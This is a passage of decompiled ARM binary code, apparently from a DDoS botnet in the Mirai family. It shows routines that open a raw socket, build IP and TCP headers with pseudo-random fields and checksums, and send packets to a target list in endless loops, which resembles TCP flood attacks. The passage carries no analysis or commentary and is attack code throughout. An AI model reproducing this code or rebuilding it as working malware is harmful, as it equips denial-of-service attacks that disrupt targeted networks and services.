                  uVar25 = DAT_000872cc ^ DAT_000872bc;
                  DAT_000872c8 = uVar9 ^ DAT_000872c0 << 0x11;
                  uVar32 = DAT_000872c4 ^ DAT_000872d4;
                  DAT_000872cc = uVar25 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                  local_30 = DAT_000872d0 + DAT_000872b8;
                  local_2c = DAT_000872d4 + DAT_000872bc + (uint)CARRY4(DAT_000872d0,DAT_000872b8);
                  DAT_000872b8 = uVar29 ^ DAT_000872b8;
                  DAT_000872bc = uVar32 ^ DAT_000872bc;
                  DAT_000872c0 = uVar9 ^ DAT_000872c0;
                  DAT_000872c4 = uVar25 ^ DAT_000872c4;
                  DAT_000872d0 = uVar32 << 0xd | uVar29 >> 0x13;
                  DAT_000872d4 = uVar29 << 0xd | uVar32 >> 0x13;
                  FUN_00036ff0(local_58 + uVar24,&local_30,uVar8 - uVar24);
                }
              }
              else {
                do {
                  *(int *)(local_58 + uVar24) = DAT_000872d0 + uVar9;
                  uVar29 = DAT_000872c4 ^ DAT_000872d4;
                  ((int *)(local_58 + uVar24))[1] =
                       DAT_000872d4 + DAT_000872bc + (uint)CARRY4(DAT_000872d0,uVar9);
                  uVar25 = DAT_000872c4 << 0x11;
                  DAT_000872c4 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
                  DAT_000872cc = DAT_000872cc ^ DAT_000872bc ^ (uVar25 | DAT_000872c0 >> 0xf);
                  uVar25 = DAT_000872c0 ^ DAT_000872d0;
                  DAT_000872bc = uVar29 ^ DAT_000872bc;
                  DAT_000872d4 = uVar25 << 0xd | uVar29 >> 0x13;
                  DAT_000872d0 = uVar29 << 0xd | uVar25 >> 0x13;
                  DAT_000872b8 = uVar25 ^ uVar9;
                  uVar9 = DAT_000872c8 ^ uVar9;
                  DAT_000872c8 = uVar9 ^ DAT_000872c0 << 0x11;
                  DAT_000872c0 = uVar9 ^ DAT_000872c0;
                  uVar25 = uVar24 + 0x10;
                  uVar24 = uVar24 + 8;
                  uVar9 = DAT_000872b8;
                } while (uVar25 <= uVar8);
                if (uVar24 < uVar8) goto LAB_0003c884;
              }
            }
            else {
              local_34 = uVar27;
              local_58 = thunk_FUN_0005c234(uVar27);
              if (local_58 != 0) {
                FUN_00036ff0(local_58,local_94,uVar27);
                goto LAB_0003c928;
              }
LAB_0003c7dc:
              local_58 = 0;
            }
LAB_0003c928:
            local_40 = local_34;
            FUN_00036ff0(puVar6 + 0x18,local_58);
          }
          uVar37 = *puVar36;
          *(uint *)(puVar6 + 8) = uVar37;
          puVar38 = puVar6 + 0x14;
          puVar6[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
          uVar30 = DAT_000872c4 ^ DAT_000872d4;
          uVar25 = DAT_000872c0 ^ DAT_000872d0;
          uVar24 = uVar25 ^ DAT_000872b8;
          uVar8 = uVar30 << 0xd | uVar25 >> 0x13;
          uVar35 = DAT_000872c8 ^ DAT_000872b8 ^ DAT_000872c0;
          uVar32 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
          uVar9 = uVar35 ^ uVar8;
          puVar6[0xc] = (short)uVar8 + (short)uVar24;
          uVar33 = uVar32 ^ (uVar25 << 0xd | uVar30 >> 0x13);
          local_48 = uVar9 << 0xd | uVar33 >> 0x13;
          local_7c = uVar33 << 0xd | uVar9 >> 0x13;
          uVar29 = DAT_000872cc ^ DAT_000872bc ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf) ^
                   uVar30 ^ DAT_000872bc;
          local_78 = uVar29 ^ (uVar32 << 0x11 | uVar35 >> 0xf);
          uVar29 = uVar29 ^ uVar32;
          uVar33 = uVar33 ^ uVar30 ^ DAT_000872bc;
          uVar9 = uVar9 ^ uVar24;
          uVar24 = DAT_000872c8 ^ DAT_000872b8 ^ DAT_000872c0 << 0x11 ^ uVar24;
          uVar32 = uVar24 ^ uVar35 << 0x11;
          uVar24 = uVar24 ^ uVar35;
          uVar25 = *(uint *)(puVar6 + 6);
          *(uint *)(puVar6 + 0x10) = uVar25;
          *(uint *)(puVar6 + 0x12) = uVar37;
          DAT_000872b8 = uVar9;
          DAT_000872bc = uVar33;
          DAT_000872c0 = uVar24;
          DAT_000872c4 = uVar29;
          DAT_000872c8 = uVar32;
          DAT_000872cc = local_78;
          DAT_000872d0 = local_7c;
          DAT_000872d4 = local_48;
          uVar3 = FUN_0005db10(local_40 + 0x1c & 0xffff);
          puVar6[0xb] = uVar3;
          uVar7 = FUN_0005db10(local_40 + 0x30 & 0xffff);
          puVar6[1] = (short)uVar7;
          uVar8 = local_88;
          if (local_88 == 0) {
            local_48 = uVar29 ^ local_48;
            uVar30 = uVar24 ^ local_7c;
            DAT_000872d0 = local_48 << 0xd | uVar30 >> 0x13;
            DAT_000872d4 = uVar30 << 0xd | local_48 >> 0x13;
            uVar8 = uVar29 << 0x11;
            uVar29 = local_78 ^ uVar33 ^ uVar29;
            DAT_000872cc = local_78 ^ uVar33 ^ (uVar8 | uVar24 >> 0xf);
            uVar33 = local_48 ^ uVar33;
            DAT_000872b8 = uVar30 ^ uVar9;
            uVar8 = uVar32 ^ uVar9;
            uVar32 = uVar8 ^ uVar24 << 0x11;
            uVar24 = uVar8 ^ uVar24;
            uVar8 = local_7c + uVar9 & 0xffff;
            uVar9 = DAT_000872b8;
            DAT_000872bc = uVar33;
            DAT_000872c0 = uVar24;
            DAT_000872c4 = uVar29;
            DAT_000872c8 = uVar32;
            local_7c = DAT_000872d0;
            local_78 = DAT_000872cc;
            local_48 = DAT_000872d4;
          }
          uVar4 = FUN_0005db10(uVar8);
          *puVar38 = uVar4;
          uVar8 = local_8c;
          if (local_8c == 0) {
            DAT_000872c8 = uVar32 ^ uVar9 ^ uVar24 << 0x11;
            uVar8 = uVar24 ^ local_7c;
            DAT_000872c0 = uVar32 ^ uVar9 ^ uVar24;
            DAT_000872cc = local_78 ^ uVar33 ^ (uVar29 << 0x11 | uVar24 >> 0xf);
            DAT_000872c4 = local_78 ^ uVar33 ^ uVar29;
            uVar29 = uVar29 ^ local_48;
            DAT_000872b8 = uVar8 ^ uVar9;
            DAT_000872bc = uVar29 ^ uVar33;
            DAT_000872d4 = uVar8 << 0xd | uVar29 >> 0x13;
            DAT_000872d0 = uVar29 << 0xd | uVar8 >> 0x13;
            uVar8 = local_7c + uVar9 & 0xffff;
          }
          uVar3 = FUN_0005db10(uVar8);
          uVar8 = local_40 + 8;
          puVar6[0x15] = uVar3;
          iVar5 = FUN_0005db10(uVar8 & 0xffff);
          puVar6[0x16] = (short)iVar5;
          puVar6[5] = 0;
          iVar10 = FUN_0005dbe8(*puVar6);
          iVar11 = FUN_0005dbe8(puVar6[1]);
          iVar12 = FUN_0005dbe8(puVar6[2]);
          iVar13 = FUN_0005dbe8(puVar6[3]);
          iVar14 = FUN_0005dbe8(puVar6[4]);
          iVar15 = FUN_0005dbe8(puVar6[5]);
          iVar16 = FUN_0005dbe8(puVar6[6]);
          iVar17 = FUN_0005dbe8(puVar6[7]);
          iVar18 = FUN_0005dbe8(puVar6[8]);
          iVar19 = FUN_0005dbe8(puVar6[9]);
          uVar9 = iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17 + iVar18 +
                  iVar19;
          if (0xffff < uVar9) {
            do {
              uVar9 = (uVar9 >> 0x10) + (uVar9 & 0xffff);
            } while (uVar9 >> 0x10 != 0);
          }
          puVar6[0xf] = 0;
          puVar6[5] = ~(ushort)uVar9;
          iVar10 = FUN_0005dbe8(puVar6[10]);
          iVar11 = FUN_0005dbe8(puVar6[0xb]);
          iVar12 = FUN_0005dbe8(puVar6[0xc]);
          iVar13 = FUN_0005dbe8(puVar6[0xd]);
          iVar14 = FUN_0005dbe8(puVar6[0xe]);
          iVar15 = FUN_0005dbe8(puVar6[0xf]);
          iVar16 = FUN_0005dbe8(puVar6[0x10]);
          iVar17 = FUN_0005dbe8(puVar6[0x11]);
          iVar18 = FUN_0005dbe8(puVar6[0x12]);
          iVar19 = FUN_0005dbe8(puVar6[0x13]);
          uVar9 = iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17 + iVar18 +
                  iVar19;
          if (0xffff < uVar9) {
            do {
              uVar9 = (uVar9 >> 0x10) + (uVar9 & 0xffff);
            } while (uVar9 >> 0x10 != 0);
          }
          iVar10 = 0;
          uVar9 = ~uVar9;
          puVar6[0x17] = 0;
          puVar6[0xf] = (short)uVar9;
          if (1 < (int)uVar8) {
            puVar22 = puVar38;
            if (local_40 < 0xfffffffa) {
              auVar40 = ZEXT816(0);
              uVar9 = (local_40 + 6 >> 1) + 1;
              uVar29 = uVar9 & 0xfffffffc;
              uVar8 = uVar8 + uVar29 * -2;
              uVar24 = uVar29;
              do {
                uVar41 = *(undefined8 *)puVar22;
                puVar22 = puVar22 + 4;
                uVar24 = uVar24 - 4;
                auVar40 = VectorAdd(auVar40,uVar41,2,1);
              } while (uVar24 != 0);
              uVar41 = VectorAdd(auVar40._0_8_,auVar40._8_8_,4);
              puVar38 = puVar38 + uVar29;
              iVar10 = (int)uVar41 + (int)((ulonglong)uVar41 >> 0x20);
              puVar22 = puVar38;
              if (uVar9 == uVar29) goto LAB_0003ce18;
            }
            do {
              puVar38 = puVar22 + 1;
              uVar9 = uVar8 - 2;
              iVar10 = iVar10 + (uint)*puVar22;
              bVar39 = 3 < uVar8;
              uVar8 = uVar9;
              puVar22 = puVar38;
            } while (bVar39);
          }
LAB_0003ce18:
          if (uVar8 == 1) {
            uVar9 = (uint)(byte)*puVar38;
          }
          if (uVar8 == 1) {
            iVar10 = iVar10 + uVar9;
          }
          iVar11 = FUN_0005db10(*(undefined1 *)((int)puVar6 + 0x1d));
          uVar8 = iVar5 + (uVar25 >> 0x10) + (uVar25 & 0xffff) + (uVar37 >> 0x10) +
                  (uVar37 & 0xffff) + iVar10 + iVar11;
          if (0xffff < uVar8) {
            do {
              uVar8 = (uVar8 >> 0x10) + (uVar8 & 0xffff);
            } while (uVar8 >> 0x10 != 0);
          }
          puVar6[0x17] = ~(ushort)uVar8;
          uVar7 = FUN_0005dbe8(uVar7);
          FUN_0005dc84(iVar21,puVar6,uVar7,0,puVar36 + 2,0x10);
          if (!bVar1) {
            thunk_FUN_0005b784(local_58);
            local_58 = 0;
          }
          iVar5 = *(int *)(param_1 + 0xc);
          iVar28 = iVar28 + 1;
        } while (iVar28 < iVar5);
      } while( true );
    }
    FUN_00063784(iVar21);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003cee0 @ 0003cee0
// ---------------------------------------------------------

void FUN_0003cee0(int param_1)

{
  bool bVar1;
  char cVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  int iVar5;
  undefined2 *puVar6;
  undefined4 uVar7;
  uint uVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  ushort *puVar18;
  byte bVar20;
  int iVar21;
  int iVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  char *pcVar26;
  int iVar27;
  uint uVar28;
  uint uVar29;
  int *piVar30;
  char *pcVar31;
  uint uVar32;
  uint *puVar33;
  int iVar34;
  uint uVar35;
  uint uVar36;
  uint uVar37;
  uint uVar38;
  uint uVar39;
  uint uVar40;
  uint uVar41;
  uint uVar42;
  undefined8 uVar43;
  undefined1 auVar44 [16];
  uint local_60;
  uint local_5c;
  uint local_54;
  uint local_50;
  uint local_40;
  uint local_3c;
  uint local_38;
  undefined4 local_34;
  int local_30;
  int local_2c;
  ushort *puVar19;
  
  pcVar31 = *(char **)(param_1 + 0x18);
  if (pcVar31 == (char *)0x0) {
    local_5c = 0;
    local_38 = 0x200;
    bVar1 = false;
    local_60 = 0;
  }
  else {
    local_5c = 0;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003cf6c:
      iVar21 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar21 = 0;
      pcVar26 = pcVar31;
      do {
        if (*pcVar26 == '\0') {
          if (*(undefined2 **)(pcVar31 + iVar21 * 0xc + 4) != (undefined2 *)0x0) {
            local_5c = FUN_0005dbe8(**(undefined2 **)(pcVar31 + iVar21 * 0xc + 4));
            goto LAB_0003cf6c;
          }
          break;
        }
        iVar21 = iVar21 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar21);
      local_5c = 0;
      iVar21 = *(int *)(param_1 + 0x10);
    }
    local_60 = 0;
    if (0 < iVar21) {
      iVar22 = 0;
      pcVar26 = pcVar31;
      do {
        if (*pcVar26 == '\x01') {
          if (*(undefined2 **)(pcVar31 + iVar22 * 0xc + 4) != (undefined2 *)0x0) {
            local_60 = FUN_0005dbe8(**(undefined2 **)(pcVar31 + iVar22 * 0xc + 4));
            goto LAB_0003cfe0;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (iVar21 != iVar22);
      local_60 = 0;
    }
LAB_0003cfe0:
    local_38 = 0x200;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar21 = 0;
      pcVar26 = pcVar31;
      do {
        if (*pcVar26 == '\x02') {
          if (*(int *)(pcVar31 + iVar21 * 0xc + 4) != 0) {
            local_38 = FUN_0005dbe8();
          }
          iVar21 = *(int *)(param_1 + 0x10);
          if (iVar21 < 1) goto LAB_0003d0a0;
          goto LAB_0003d050;
        }
        iVar21 = iVar21 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar21);
    }
    local_38 = 0x200;
    iVar21 = *(int *)(param_1 + 0x10);
    if (0 < iVar21) {
LAB_0003d050:
      iVar22 = 0;
      pcVar26 = pcVar31;
      do {
        if (*pcVar26 == '\x05') {
          if (*(undefined4 **)(pcVar31 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            cVar2 = FUN_0005dbe0(**(undefined4 **)(pcVar31 + iVar22 * 0xc + 4));
            bVar1 = cVar2 == '\0';
            goto LAB_0003d0a4;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (iVar21 != iVar22);
    }
LAB_0003d0a0:
    bVar1 = false;
  }
LAB_0003d0a4:
  iVar21 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar21 != 0) && (iVar22 = FUN_0005ddb4(2,3,6), iVar22 != -1)) {
    local_34 = 1;
    iVar5 = FUN_0005dcb4(iVar22,0,3,&local_34,4);
    if (iVar5 != -1) {
      iVar5 = *(int *)(param_1 + 0xc);
      if (0 < iVar5) {
        iVar34 = 0;
        do {
          iVar5 = *(int *)(param_1 + 0x14);
          puVar6 = (undefined2 *)FUN_0005b388(0x5e6,1);
          *(undefined2 **)(iVar21 + iVar34 * 4) = puVar6;
          FUN_00061b28(puVar6 + 5,0,0x5dc);
          puVar6[4] = 0x640;
          *puVar6 = 0x45;
          puVar6[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
          uVar35 = DAT_000872c0 ^ DAT_000872d0;
          uVar32 = DAT_000872c4 ^ DAT_000872d4;
          uVar23 = DAT_000872c8 ^ DAT_000872b8;
          DAT_000872c8 = uVar23 ^ DAT_000872c0 << 0x11;
          DAT_000872d0 = uVar32 << 0xd | uVar35 >> 0x13;
          DAT_000872d4 = uVar35 << 0xd | uVar32 >> 0x13;
          uVar29 = DAT_000872c4 << 0x11;
          DAT_000872c4 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
          DAT_000872cc = DAT_000872cc ^ DAT_000872bc ^ (uVar29 | DAT_000872c0 >> 0xf);
          DAT_000872b8 = uVar35 ^ DAT_000872b8;
          DAT_000872bc = uVar32 ^ DAT_000872bc;
          DAT_000872c0 = uVar23 ^ DAT_000872c0;
          uVar3 = FUN_0005db10(local_38 + 0x28 & 0xffff);
          puVar6[1] = uVar3;
          puVar6[3] = 0;
          uVar7 = FUN_00052090();
          *(undefined4 *)(puVar6 + 6) = uVar7;
          uVar23 = DAT_000872c0;
          uVar29 = DAT_000872b8;
          *(undefined4 *)(puVar6 + 8) = *(undefined4 *)(iVar5 + iVar34 * 0x18);
          if (local_60 == 0) {
            uVar35 = uVar23 ^ DAT_000872d0;
            local_40 = DAT_000872cc ^ DAT_000872bc ^ (DAT_000872c4 << 0x11 | uVar23 >> 0xf);
            uVar32 = DAT_000872c4 ^ DAT_000872d4;
            uVar28 = uVar32 ^ DAT_000872bc;
            uVar36 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
            uVar24 = uVar35 << 0xd | uVar32 >> 0x13;
            uVar37 = uVar32 << 0xd | uVar35 >> 0x13;
            uVar35 = uVar35 ^ uVar29;
            local_3c = DAT_000872c8 ^ uVar29 ^ uVar23 << 0x11;
            uVar23 = DAT_000872c8 ^ uVar29 ^ uVar23;
            uVar32 = DAT_000872d0 + uVar29 & 0xffff;
          }
          else {
            local_3c = DAT_000872c8;
            local_40 = DAT_000872cc;
            uVar32 = local_60;
            uVar35 = uVar29;
            uVar37 = DAT_000872d0;
            uVar28 = DAT_000872bc;
            uVar24 = DAT_000872d4;
            uVar36 = DAT_000872c4;
          }
          uVar3 = FUN_0005db10(uVar32);
          puVar6[10] = uVar3;
          uVar29 = local_5c;
          if (local_5c == 0) {
            uVar38 = uVar23 ^ uVar37;
            uVar29 = local_40 ^ uVar28;
            local_40 = uVar29 ^ (uVar36 << 0x11 | uVar23 >> 0xf);
            uVar32 = uVar36 ^ uVar24;
            uVar28 = uVar32 ^ uVar28;
            uVar24 = uVar38 << 0xd | uVar32 >> 0x13;
            uVar36 = uVar29 ^ uVar36;
            uVar29 = local_3c ^ uVar35;
            local_3c = uVar29 ^ uVar23 << 0x11;
            uVar23 = uVar29 ^ uVar23;
            uVar29 = uVar37 + uVar35 & 0xffff;
            uVar35 = uVar38 ^ uVar35;
            uVar37 = uVar32 << 0xd | uVar38 >> 0x13;
          }
          uVar3 = FUN_0005db10(uVar29);
          uVar24 = uVar36 ^ uVar24;
          puVar6[0xb] = uVar3;
          uVar29 = uVar23 ^ uVar37;
          puVar6[0x11] = (short)uVar37 + (short)uVar35;
          uVar40 = uVar24 << 0xd | uVar29 >> 0x13;
          uVar37 = uVar29 << 0xd | uVar24 >> 0x13;
          uVar24 = uVar24 ^ uVar28;
          uVar42 = local_40 ^ uVar28 ^ (uVar36 << 0x11 | uVar23 >> 0xf);
          uVar29 = uVar29 ^ uVar35;
          uVar38 = local_3c ^ uVar35 ^ uVar23 << 0x11;
          uVar23 = local_3c ^ uVar35 ^ uVar23;
          uVar36 = local_40 ^ uVar28 ^ uVar36;
          uVar32 = 0;
          DAT_000872b8 = uVar29;
          DAT_000872bc = uVar24;
          DAT_000872c0 = uVar23;
          DAT_000872c4 = uVar36;
          DAT_000872c8 = uVar38;
          DAT_000872cc = uVar42;
          DAT_000872d0 = uVar40;
          DAT_000872d4 = uVar37;
          puVar6[0x10] = puVar6[0x10] & 0xc00f | 0x1050;
          if (local_38 < 8) {
            if (local_38 != 0) {
LAB_0003d134:
              DAT_000872c0 = uVar38 ^ uVar29 ^ uVar23;
              DAT_000872c8 = uVar38 ^ uVar29 ^ uVar23 << 0x11;
              uVar35 = uVar23 ^ uVar40;
              DAT_000872c4 = uVar42 ^ uVar24 ^ uVar36;
              DAT_000872cc = uVar42 ^ uVar24 ^ (uVar36 << 0x11 | uVar23 >> 0xf);
              uVar36 = uVar36 ^ uVar37;
              DAT_000872bc = uVar36 ^ uVar24;
              DAT_000872d4 = uVar35 << 0xd | uVar36 >> 0x13;
              DAT_000872b8 = uVar35 ^ uVar29;
              DAT_000872d0 = uVar36 << 0xd | uVar35 >> 0x13;
              local_30 = uVar40 + uVar29;
              local_2c = uVar37 + uVar24 + (uint)CARRY4(uVar40,uVar29);
              FUN_00036ff0((int)puVar6 + uVar32 + 0x28,&local_30,local_38 - uVar32);
            }
          }
          else {
            do {
              piVar30 = (int *)((int)puVar6 + uVar32 + 0x28);
              *piVar30 = uVar40 + uVar29;
              uVar28 = uVar42 ^ uVar24;
              piVar30[1] = uVar37 + uVar24 + (uint)CARRY4(uVar40,uVar29);
              uVar39 = uVar36 ^ uVar37;
              uVar42 = uVar28 ^ (uVar36 << 0x11 | uVar23 >> 0xf);
              uVar35 = uVar23 ^ uVar40;
              uVar24 = uVar39 ^ uVar24;
              uVar36 = uVar28 ^ uVar36;
              uVar37 = uVar35 << 0xd | uVar39 >> 0x13;
              uVar40 = uVar39 << 0xd | uVar35 >> 0x13;
              uVar28 = uVar38 ^ uVar29;
              uVar29 = uVar35 ^ uVar29;
              uVar38 = uVar28 ^ uVar23 << 0x11;
              uVar23 = uVar28 ^ uVar23;
              uVar35 = uVar32 + 0x10;
              uVar32 = uVar32 + 8;
            } while (uVar35 <= local_38);
            DAT_000872b8 = uVar29;
            DAT_000872bc = uVar24;
            DAT_000872c0 = uVar23;
            DAT_000872c4 = uVar36;
            DAT_000872c8 = uVar38;
            DAT_000872cc = uVar42;
            DAT_000872d0 = uVar40;
            DAT_000872d4 = uVar37;
            if (uVar32 < local_38) goto LAB_0003d134;
          }
          iVar5 = *(int *)(param_1 + 0xc);
          iVar34 = iVar34 + 1;
        } while (iVar34 < iVar5);
      }
      uVar29 = (local_38 + 0x12 >> 1) + 1;
      uVar23 = uVar29 & 0xfffffffc;
      uVar3 = FUN_0005db10(local_38 + 0x28 & 0xffff);
      iVar34 = FUN_0005db10(local_38 + 0x14 & 0xffff);
      do {
        do {
        } while (iVar5 < 1);
        iVar27 = 0;
        do {
          uVar36 = DAT_000872d0;
          uVar24 = DAT_000872c8;
          uVar28 = DAT_000872c4;
          uVar37 = DAT_000872c0;
          uVar35 = DAT_000872bc;
          uVar32 = DAT_000872b8;
          puVar33 = (uint *)(*(int *)(param_1 + 0x14) + iVar27 * 0x18);
          local_40 = DAT_000872c8;
          uVar38 = DAT_000872c4;
          uVar42 = DAT_000872bc;
          uVar40 = DAT_000872d0;
          uVar39 = DAT_000872b8;
          uVar41 = DAT_000872d4;
          uVar25 = DAT_000872cc;
          if ((char)puVar33[1] != ' ') {
            uVar38 = DAT_000872cc ^ DAT_000872bc;
            uVar42 = DAT_000872c4 ^ DAT_000872d4;
            uVar25 = uVar38 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            uVar39 = DAT_000872c0 ^ DAT_000872d0;
            uVar40 = uVar42 << 0xd | uVar39 >> 0x13;
            uVar41 = uVar39 << 0xd | uVar42 >> 0x13;
            bVar20 = 0x20 - (char)puVar33[1];
            uVar8 = FUN_0005db08(-1 << (uint)bVar20);
            uVar42 = uVar42 ^ uVar35;
            uVar39 = uVar39 ^ uVar32;
            local_40 = uVar24 ^ uVar32 ^ uVar37 << 0x11;
            uVar37 = uVar24 ^ uVar32 ^ uVar37;
            uVar38 = uVar38 ^ uVar28;
            uVar35 = puVar33[3];
            DAT_000872b8 = uVar39;
            DAT_000872bc = uVar42;
            DAT_000872c0 = uVar37;
            DAT_000872c4 = uVar38;
            DAT_000872c8 = local_40;
            DAT_000872cc = uVar25;
            DAT_000872d0 = uVar40;
            DAT_000872d4 = uVar41;
            uVar32 = FUN_0005db08(uVar36 + uVar32 & ~(-1 << (uint)bVar20));
            uVar32 = uVar32 | uVar35 & uVar8;
            puVar33[3] = uVar32;
            *puVar33 = uVar32;
          }
          puVar6 = *(undefined2 **)(iVar21 + iVar27 * 4);
          if (!bVar1) {
            uVar35 = 0;
            uVar32 = uVar39;
            if (local_38 < 8) {
              if (local_38 != 0) {
LAB_0003d840:
                local_30 = uVar40 + uVar39;
                local_2c = uVar41 + uVar42 + (uint)CARRY4(uVar40,uVar39);
                FUN_00036ff0((int)puVar6 + uVar35 + 0x28,&local_30,local_38 - uVar35);
                uVar35 = uVar25 ^ uVar42;
                uVar28 = uVar38 ^ uVar41;
                uVar25 = uVar35 ^ (uVar38 << 0x11 | uVar37 >> 0xf);
                uVar32 = uVar37 ^ uVar40;
                uVar42 = uVar28 ^ uVar42;
                uVar41 = uVar32 << 0xd | uVar28 >> 0x13;
                uVar40 = uVar28 << 0xd | uVar32 >> 0x13;
                uVar38 = uVar35 ^ uVar38;
                uVar35 = local_40 ^ uVar39;
                local_40 = uVar35 ^ uVar37 << 0x11;
                uVar37 = uVar35 ^ uVar37;
                uVar39 = uVar32 ^ uVar39;
              }
            }
            else {
              do {
                uVar28 = uVar38 ^ uVar41;
                piVar30 = (int *)((int)puVar6 + uVar35 + 0x28);
                *piVar30 = uVar40 + uVar32;
                piVar30[1] = uVar41 + uVar42 + (uint)CARRY4(uVar40,uVar32);
                uVar24 = uVar25 ^ uVar42;
                uVar25 = uVar24 ^ (uVar38 << 0x11 | uVar37 >> 0xf);
                uVar40 = uVar37 ^ uVar40;
                uVar39 = uVar40 ^ uVar32;
                uVar42 = uVar28 ^ uVar42;
                uVar41 = uVar40 << 0xd | uVar28 >> 0x13;
                uVar40 = uVar28 << 0xd | uVar40 >> 0x13;
                uVar32 = local_40 ^ uVar32;
                uVar28 = uVar35 + 0x10;
                local_40 = uVar32 ^ uVar37 << 0x11;
                uVar37 = uVar32 ^ uVar37;
                uVar38 = uVar24 ^ uVar38;
                uVar35 = uVar35 + 8;
                uVar32 = uVar39;
              } while (uVar28 <= local_38);
              DAT_000872b8 = uVar39;
              DAT_000872bc = uVar42;
              DAT_000872c0 = uVar37;
              DAT_000872c4 = uVar38;
              DAT_000872c8 = local_40;
              DAT_000872cc = uVar25;
              DAT_000872d0 = uVar40;
              DAT_000872d4 = uVar41;
              if (uVar35 < local_38) goto LAB_0003d840;
            }
          }
          puVar6[2] = (short)uVar40 + (short)uVar39;
          uVar28 = *puVar33;
          puVar6[1] = uVar3;
          *(uint *)(puVar6 + 8) = uVar28;
          local_54 = uVar25 ^ uVar42 ^ (uVar38 << 0x11 | uVar37 >> 0xf);
          uVar40 = uVar37 ^ uVar40;
          uVar41 = uVar38 ^ uVar41;
          uVar24 = local_40 ^ uVar39 ^ uVar37 << 0x11;
          uVar38 = uVar25 ^ uVar42 ^ uVar38;
          local_50 = uVar40 << 0xd | uVar41 >> 0x13;
          uVar35 = uVar41 << 0xd | uVar40 >> 0x13;
          uVar40 = uVar40 ^ uVar39;
          uVar37 = local_40 ^ uVar39 ^ uVar37;
          uVar41 = uVar41 ^ uVar42;
          uVar32 = local_60;
          if (local_60 == 0) {
            uVar42 = uVar37 ^ uVar35;
            uVar39 = local_54 ^ uVar41;
            local_54 = uVar39 ^ (uVar38 << 0x11 | uVar37 >> 0xf);
            uVar36 = uVar38 ^ local_50;
            uVar41 = uVar36 ^ uVar41;
            local_50 = uVar42 << 0xd | uVar36 >> 0x13;
            uVar32 = uVar24 ^ uVar40;
            uVar24 = uVar32 ^ uVar37 << 0x11;
            uVar37 = uVar32 ^ uVar37;
            uVar38 = uVar39 ^ uVar38;
            uVar32 = uVar35 + uVar40 & 0xffff;
            uVar40 = uVar42 ^ uVar40;
            uVar35 = uVar36 << 0xd | uVar42 >> 0x13;
          }
          uVar4 = FUN_0005db10(uVar32);
          puVar6[10] = uVar4;
          uVar32 = local_5c;
          if (local_5c == 0) {
            uVar36 = local_54 ^ uVar41;
            uVar42 = uVar37 ^ uVar35;
            local_54 = uVar36 ^ (uVar38 << 0x11 | uVar37 >> 0xf);
            uVar32 = uVar38 ^ local_50;
            uVar38 = uVar36 ^ uVar38;
            uVar41 = uVar32 ^ uVar41;
            local_50 = uVar42 << 0xd | uVar32 >> 0x13;
            uVar36 = uVar35 + uVar40;
            uVar35 = uVar32 << 0xd | uVar42 >> 0x13;
            uVar32 = uVar24 ^ uVar40;
            uVar24 = uVar32 ^ uVar37 << 0x11;
            uVar37 = uVar32 ^ uVar37;
            uVar32 = uVar36 & 0xffff;
            uVar40 = uVar42 ^ uVar40;
          }
          uVar4 = FUN_0005db10(uVar32);
          local_50 = uVar38 ^ local_50;
          uVar39 = uVar24 ^ uVar40 ^ uVar37;
          puVar6[0xb] = uVar4;
          puVar6[5] = 0;
          *(uint *)(puVar6 + 0xe) = uVar35 + uVar40 & 0xffff;
          uVar32 = local_54 ^ uVar41 ^ uVar38;
          uVar42 = local_54 ^ uVar41 ^ (uVar38 << 0x11 | uVar37 >> 0xf) ^ local_50 ^ uVar41;
          uVar35 = uVar37 ^ uVar35;
          uVar25 = uVar32 ^ (uVar35 << 0xd | local_50 >> 0x13);
          uVar36 = uVar25 ^ local_50 ^ uVar41;
          uVar38 = uVar42 ^ uVar32;
          uVar41 = uVar42 ^ (uVar32 << 0x11 | uVar39 >> 0xf) ^ uVar36;
          DAT_000872c4 = uVar41 ^ uVar38;
          uVar42 = uVar35 ^ uVar40;
          uVar32 = local_50 << 0xd | uVar35 >> 0x13;
          uVar37 = uVar24 ^ uVar40 ^ uVar37 << 0x11 ^ uVar42;
          uVar40 = uVar39 ^ uVar32;
          uVar35 = uVar40 ^ uVar42;
          uVar24 = uVar37 ^ uVar39;
          uVar37 = uVar37 ^ uVar39 << 0x11 ^ uVar35;
          DAT_000872c0 = uVar37 ^ uVar24;
          DAT_000872c8 = uVar37 ^ uVar24 << 0x11;
          DAT_000872cc = uVar41 ^ (uVar38 << 0x11 | uVar24 >> 0xf);
          *(uint *)(puVar6 + 0xc) = uVar32 + uVar42 & 0xffff;
          uVar32 = uVar25 << 0xd | uVar40 >> 0x13;
          puVar6[0x11] = (short)uVar32 + (short)uVar35;
          uVar24 = uVar24 ^ uVar32;
          DAT_000872b8 = uVar24 ^ uVar35;
          uVar38 = uVar38 ^ (uVar40 << 0xd | uVar25 >> 0x13);
